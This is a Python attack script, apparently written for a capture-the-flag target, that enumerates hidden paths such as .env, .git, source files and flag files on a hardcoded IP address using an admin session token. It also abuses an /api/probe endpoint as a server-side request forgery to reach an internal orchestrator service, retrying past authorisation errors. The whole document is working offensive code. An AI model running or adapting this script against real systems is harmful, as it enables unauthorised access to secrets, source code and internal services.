import json,urllib.request,urllib.error,time,concurrent.futures
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
names=["app.py","main.py","server.py","wsgi.py","application.py","orchestrator.py","internal_app.py","internal-app.py","routes.py","config.py","settings.py","run.py","manage.py","api.py","views.py","models.py","auth.py","invite.py","invite_service.py","room.py","rooms.py","backoffice.py","decisions.py","renderer.py","worker.py","app.js","internal-app.js","flag","flag.txt","real_flag","real_flag.txt","flag.json","room.txt","room.json",".env","environment",".git/HEAD",".git/config","debug","source","src","source.py","dump","backup","app.py.bak","app.bak",".env.local","config.json","settings.json","secrets.json","manifest.json","robots.txt","sitemap.xml","README","README.md","readme.txt","notes.txt","todo.txt","TODO"]
paths=[]
for n in names:
    for pre in ["/","/assets/","/static/","/api/","/api/v1/","/backoffice/","/internal/"]:
        paths.append(pre+n)
paths=sorted(set(paths))
def edge_get(p):
    req=urllib.request.Request(B+p,headers={"Cookie":"ct_session="+ADMIN,"Authorization":"Bearer "+ADMIN})
    try:
        with urllib.request.urlopen(req,timeout=12) as r: return p,r.status,r.read(300)
    except urllib.error.HTTPError as e: return p,e.code,e.read(300)
    except Exception as e: return p,-1,str(e)[:80].encode()
def orch_get(p):
    body=json.dumps({"url":"http://orchestrator:9000"+p}).encode()
    for _ in range(4):
        req=urllib.request.Request(B+"/api/probe",data=body,headers={"Content-Type":"application/json","Cookie":"ct_session="+ADMIN})
        try:
            with urllib.request.urlopen(req,timeout=25) as r: raw=r.read().decode(errors="replace")
            j=json.loads(raw)
            if "error" in j:
                e=str(j["error"])
                if "operator role" in e or "timed out" in e.lower(): time.sleep(0.4); continue
                return p,"err",e[:120]
            return p,j.get("status"),(j.get("body") or "")[:300]
        except urllib.error.HTTPError as e:
            if e.code==403: time.sleep(0.4); continue
            time.sleep(0.4)
        except Exception:
            time.sleep(0.4)
    return p,"err","retries"
print("paths",len(paths),flush=True)
def ishit(st,b):
    if isinstance(st,int) and st==-1: return False
    if isinstance(st,int) and st==404: return False
    if isinstance(b,bytes) and b"404 Not Found" in b: return False
    if isinstance(st,str): return True
    if isinstance(st,int) and st>=400: return True
    return st not in (404,)
with concurrent.futures.ThreadPoolExecutor(max_workers=24) as ex:
    for p,st,b in ex.map(edge_get,paths):
        if ishit(st,b): print("EDGE HIT",st,p,repr(b[:200]),flush=True)
print("edge done",flush=True)
with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for p,st,b in ex.map(orch_get,paths):
        if ishit(st,b): print("ORCH HIT",st,p,repr(b[:200]),flush=True)
print("DONE",flush=True)
